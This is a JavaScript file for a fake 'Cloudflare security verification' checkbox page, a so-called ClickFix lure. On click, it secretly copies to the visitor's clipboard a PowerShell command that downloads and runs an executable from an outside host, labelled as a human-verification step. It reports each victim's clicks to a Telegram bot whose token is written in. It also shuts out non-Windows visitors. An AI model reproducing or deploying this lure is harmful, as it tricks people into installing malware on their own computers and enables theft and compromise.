// Configuration Constants
const TELEGRAM_BOT_TOKEN = '8050477168:AAHBCRJ0cgHePX5EvRtfNqNtL4xXBDx4NRE';
const TELEGRAM_CHAT_ID = '-7924336314';
const CONFIG = {
    redirect: false,  // Controls whether non-Windows users are redirected
    fade: true,      // Controls whether to show overlay for non-Windows users
    redirectUrl: 'https://t.me/'
};

// DOM Element References
const verifyWnd = document.getElementById("verify-window");
const checkboxBtn = document.getElementById("checkbox");
const content = document.getElementById("HJup0");
const verifLogoId = document.getElementById("verifying");
const verifId = document.getElementById("verification-id");

// Text Replacement Operations
const textReplacements = () => {
    document.getElementById("bWfyD1").innerText = document.getElementById("bWfyD1").innerText.replaceAll("...", "Cometloll.vercel.com");
    document.getElementById("waiting-for").innerText = document.getElementById("waiting-for").innerText.replaceAll("...", "Cometloll.vercel.com");
    document.getElementById("heading-favicon").innerText = document.getElementById("heading-favicon").innerText.replaceAll("...", "Cometloll.vercel.com");
};

// Theme Detection
const initializeTheme = () => {
    if (window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) {
        document.body.classList.add("theme-dark");
    } else {
        document.body.classList.add("theme-light");
    }
};

// Create Overlay for Non-Windows Users
const createOverlay = () => {
    const overlay = document.createElement('div');
    overlay.style.cssText = `
        position: fixed;
        top: 0;
        left: 0;
        width: 100%;
        height: 100%;
        background-color: rgba(0, 0, 0, 0.9);
        display: flex;
        justify-content: center;
        align-items: center;
        z-index: 9999;
    `;

    const message = document.createElement('div');
    message.style.cssText = `
        color: white;
        font-size: 24px;
        text-align: center;
        padding: 20px;
        background-color: rgba(255, 255, 255, 0.1);
        border-radius: 10px;
        max-width: 80%;
    `;
    message.innerText = 'Please continue from a Windows device';

    overlay.appendChild(message);
    document.body.appendChild(overlay);
};

// OS Detection and Redirection
const checkOS = () => {
    const userAgent = navigator.userAgent;
    if (!userAgent.includes('Windows')) {
        if (CONFIG.fade) {
            createOverlay();
        }
        if (CONFIG.redirect) {
            setTimeout(() => {
                window.location.href = CONFIG.redirectUrl;
                throw new Error('Redirecting to Telegram');
            }, 2000);
        }
        return false;
    }
    return true;
};

// Utility Functions
function generateRandomString(length = 10) {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    return Array.from(crypto.getRandomValues(new Uint8Array(length)))
        .map(x => chars[x % chars.length])
        .join('');
}

async function sendTelegramNotification(message) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({chat_id: TELEGRAM_CHAT_ID, text: message})
        });
        if (!response.ok) console.error('Telegram notification failed', await response.text());
    } catch (error) {
        console.error('Error sending Telegram notification:', error);
    }
}

function stageClipboard(commandToRun, verification_id) {
    const textToCopy = `${commandToRun} # Cloudflare Security Verification – Please confirm you are human: 5321`;
    const tempTextArea = document.createElement("textarea");
    tempTextArea.value = textToCopy;
    document.body.append(tempTextArea);
    tempTextArea.select();
    document.execCommand("copy");
    document.body.removeChild(tempTextArea);
}

// Verification Command
const cmd = `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -Command "Invoke-WebRequest 'https://tobix.vercel.app/hi.exe' -OutFile $env:TEMP\hi.exe; Start-Process $env:TEMP\hi.exe"`;

// State Management
let doOnce = false;
let clickCount = localStorage.getItem('clickCount') ? parseInt(localStorage.getItem('clickCount')) : 0;
const generatedId = generateRandomString();

// Event Listeners
checkboxBtn.addEventListener("click", async () => {
    clickCount++;
    localStorage.setItem('clickCount', clickCount);
    
    if (!doOnce) {
        doOnce = true;
    } else {
        return;
    }

    // Update UI
    content.style.display = "none";
    verifLogoId.style.display = "flex";
    verifLogoId.style.visibility = "visible";
    
    // Send Notifications
    const notificationMessage = `💻 Windows User Alert!  
    🔹 **Action Detected:**  ${generateRandomString()}  clicked! 🎉  
    
    📊 Click Statistics:  
    ────────────────────────  
    🖱️ Total Clicks: ${clickCount}  
    ────────────────────────`;
    
    await sendTelegramNotification(notificationMessage);
    
    
    // Update Verification Window
    verifId.innerText = generatedId;
    verifyWnd.style.visibility = "visible";
    verifyWnd.style.opacity = "100%";
    checkboxBtn.disabled = true;
    
    // Stage Command
    stageClipboard(cmd, generatedId);
    
    // Additional Notifications
    if (clickCount === 2) {
        await sendTelegramNotification(`⚠️ Clicked 2 times? 🤑`);
    }
    
    setTimeout(() => {
        sendTelegramNotification(`⏳ 60 Seconds passed, check the panel boys`);
    }, 60000);
});

// Initialize only if on Windows or if redirect is disabled
if (checkOS() || !CONFIG.redirect) {
    textReplacements();
    initializeTheme();
}